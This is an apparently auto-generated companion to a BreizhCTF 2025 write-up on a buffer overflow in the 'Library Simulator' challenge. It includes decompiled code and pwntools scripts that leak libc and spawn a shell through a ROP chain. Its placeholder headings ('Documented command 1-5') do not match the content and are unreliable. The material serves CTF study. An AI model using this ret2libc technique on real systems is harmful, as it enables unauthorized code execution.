# pwn - Library Simulator

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-666B7F3B785509CE`
> Repository: BreizhCTF/breizhctf-2025
> Original path: pwn/library-simulator/solve/WRITEUP.md
> Source: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/pwn/library-simulator/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Breizhctf 2025
**Difficulty:** 

## Description

Public breizhctf 2025 write-up for pwn - Library Simulator.

## Concept

Public breizhctf 2025 write-up for pwn - Library Simulator.

## Objective

Reproduce the documented solution for pwn - Library Simulator and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
unsigned int title_length;
char v5[32];

// [...]
if ( v6 == 'r' )
    {
      printf("Title length: ");
      __isoc99_scanf("%d", &title_length); // [1]
      getchar();
      if ( title_length > 0x1F ) // [2]
      {
LABEL_11:
        puts("The title is too long");
      }
      else
      {
        printf("Title: ");
        read_input(v5, title_length - 1); // [3]
        return_book((__int64)v5);
      }
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```c
void __fastcall read_input(_BYTE *a1, __int64 a2)
{
  _BYTE *v2; // rax
  __int64 n; // [rsp+0h] [rbp-20h]
  char v6; // [rsp+1Fh] [rbp-1h]

  n = a2;
  if ( a2 )
  {
    while ( n-- )
    {
      v6 = getchar();
      if ( v6 == 10 )
      {
        *a1 = 0;
        return;
      }
      v2 = a1++;
      *v2 = v6;
    }
  }
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** [*] './library_simulator'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x3ff000)
    RUNPATH:  b'.'

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```py
rop = ROP(exe)
rop.call(exe.plt["puts"], [exe.got["puts"]]) # leak libc puts address
rop.call("main") # ret2main

# exploit buffer overflow and execute the ropchain
r.sendlineafter(b"> ", b"b")
r.sendlineafter(b"length: ", b"0")
r.sendlineafter(b"Title: ", b"A"*0x38 + rop.chain())

# read the leak
r.recvuntil(b"not found\n")
leak = r.recvline()[:-1]
libc.address = u64(leak.ljust(8, b"\x00")) - libc.sym["puts"]
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```py
rop = ROP(libc)
rop.call(rop.find_gadget(["ret"])) # movaps issue
rop.call(libc.sym["system"], [next(libc.search(b"/bin/sh\x00"))])

r.sendlineafter(b"> ", b"b")
r.sendlineafter(b"length: ", b"0")
r.sendlineafter(b"Title: ", b"A"*0x38 + rop.chain())

r.sendline(b"cat /challenge/flag.txt")
```

## Source

- Repository: `BreizhCTF/breizhctf-2025`
- Path: `pwn/library-simulator/solve/WRITEUP.md`
- Commit: `a01a4f3b2a3c6df7f89a9176078272046fc1e118`
- URL: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/pwn/library-simulator/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
